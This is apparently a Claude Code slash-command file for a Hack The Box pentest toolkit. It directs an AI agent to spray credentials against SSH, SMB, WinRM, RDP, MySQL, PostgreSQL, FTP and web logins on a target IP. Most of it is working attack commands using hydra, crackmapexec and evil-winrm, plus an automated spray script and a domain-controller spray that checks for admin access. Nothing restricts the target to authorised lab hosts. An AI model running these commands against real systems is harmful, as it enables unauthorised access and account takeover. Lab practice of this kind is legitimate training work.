---
name: bb-spray
description: Credential spraying across discovered services
arguments:
  - name: target
    description: Target IP address
    required: false
  - name: user
    description: Single username to test
    required: false
  - name: pass
    description: Single password to test
    required: false
---

# Credential Spray

## Purpose
Tests discovered credentials against all identified services. Uses credentials from the state file or accepts manual input.

## Workflow

### Step 1: Load Credentials

Check state file for discovered credentials:

```bash
# Read from state file
cat .claude/blackbox-htb.local.md | grep -A 20 "## Credentials"
```

Or use provided credentials:
- Username: `{{user}}`
- Password: `{{pass}}`
- Target: `{{target}}`

### Step 2: Identify Services

Check which services are available for testing:

```bash
# From state file or nmap results
TARGET="{{target}}"

# Quick service check
nmap -p 22,445,5985,3389,3306,5432,21,23 -sV --open $TARGET
```

### Step 3: Spray Credentials

#### SSH (Port 22)
```bash
# Using sshpass
sshpass -p 'PASSWORD' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 USER@TARGET

# Using hydra
hydra -l USER -p PASSWORD ssh://TARGET

# Using crackmapexec
crackmapexec ssh TARGET -u USER -p 'PASSWORD'
```

#### SMB (Port 445)
```bash
# CrackMapExec
crackmapexec smb TARGET -u USER -p 'PASSWORD'

# Check shares
smbmap -H TARGET -u USER -p 'PASSWORD'

# Access share
smbclient //TARGET/SHARE -U 'USER%PASSWORD'
```

#### WinRM (Port 5985)
```bash
# CrackMapExec
crackmapexec winrm TARGET -u USER -p 'PASSWORD'

# Evil-WinRM
evil-winrm -i TARGET -u USER -p 'PASSWORD'
```

#### RDP (Port 3389)
```bash
# xfreerdp
xfreerdp /v:TARGET /u:USER /p:PASSWORD /cert-ignore

# CrackMapExec
crackmapexec rdp TARGET -u USER -p 'PASSWORD'
```

#### MySQL (Port 3306)
```bash
mysql -h TARGET -u USER -p'PASSWORD' -e "SELECT 1;"
```

#### PostgreSQL (Port 5432)
```bash
PGPASSWORD='PASSWORD' psql -h TARGET -U USER -c "SELECT 1;"
```

#### FTP (Port 21)
```bash
# Using lftp
lftp -u USER,PASSWORD TARGET -e "ls; quit"

# Using ftp
echo -e "USER\nPASSWORD\nls\nquit" | ftp -n TARGET
```

#### Web Login (HTTP)
```bash
# Form-based login
curl -X POST http://TARGET/login \
    -d "username=USER&password=PASSWORD" \
    -c cookies.txt -b cookies.txt -L

# Basic auth
curl -u USER:PASSWORD http://TARGET/admin/
```

### Step 4: Automated Spray Script

```bash
#!/bin/bash
TARGET="$1"
USER="$2"
PASS="$3"

echo "=== Credential Spray ==="
echo "Target: $TARGET"
echo "User: $USER"
echo "Pass: [HIDDEN]"
echo ""

# SSH
echo "[*] Testing SSH..."
timeout 5 sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no -o BatchMode=yes "$USER@$TARGET" "id" 2>/dev/null && \
    echo "[+] SSH: SUCCESS" || echo "[-] SSH: Failed"

# SMB
echo "[*] Testing SMB..."
crackmapexec smb "$TARGET" -u "$USER" -p "$PASS" 2>/dev/null | grep -q "+" && \
    echo "[+] SMB: SUCCESS" || echo "[-] SMB: Failed"

# WinRM
echo "[*] Testing WinRM..."
crackmapexec winrm "$TARGET" -u "$USER" -p "$PASS" 2>/dev/null | grep -q "+" && \
    echo "[+] WinRM: SUCCESS" || echo "[-] WinRM: Failed"

# MySQL
echo "[*] Testing MySQL..."
mysql -h "$TARGET" -u "$USER" -p"$PASS" -e "SELECT 1" 2>/dev/null && \
    echo "[+] MySQL: SUCCESS" || echo "[-] MySQL: Failed"
```

### Step 5: Password Reuse Matrix

Track results:

```markdown
## Credential Testing Results

| Username | Password | SSH | SMB | WinRM | MySQL | RDP |
|----------|----------|-----|-----|-------|-------|-----|
| jdoe | Summer2024! | YES | NO | NO | - | - |
| admin | admin123 | NO | NO | NO | YES | - |
| svc_app | Passw0rd! | NO | - | - | YES | - |
```

### Step 6: Update State

```yaml
---
credentials_tested: true
---

## Credential Spray Results

### Working Credentials
| Service | Username | Password |
|---------|----------|----------|
| SSH | jdoe | Summer2024! |
| MySQL | svc_app | Passw0rd! |

### Failed Attempts
- WinRM: All credentials failed
- SMB: All credentials failed
```

## Quick Commands

```bash
# Spray single cred against all services
crackmapexec smb TARGET -u USER -p 'PASS'
crackmapexec winrm TARGET -u USER -p 'PASS'
crackmapexec ssh TARGET -u USER -p 'PASS'

# Spray multiple users/passwords
crackmapexec smb TARGET -u users.txt -p passwords.txt --continue-on-success

# Create user/pass files from state
grep -E "^\|.*\|.*\|" .claude/blackbox-htb.local.md | awk -F'|' '{print $2}' | tr -d ' ' > users.txt
grep -E "^\|.*\|.*\|" .claude/blackbox-htb.local.md | awk -F'|' '{print $3}' | tr -d ' ' > passwords.txt
```

## Domain Environments

For Active Directory:

```bash
# Domain authentication
crackmapexec smb TARGET -u USER -p 'PASS' -d DOMAIN

# Test all found creds against DC
crackmapexec smb DC_IP -u users.txt -p passwords.txt -d DOMAIN --continue-on-success

# Check for Pwn3d (admin access)
crackmapexec smb TARGET -u USER -p 'PASS' -d DOMAIN | grep "Pwn3d"
```

## Related
- `credential-hunter` agent - Find credentials first
- `/bb-enum` - Service enumeration
- `/bb-ad` - Active Directory specific testing
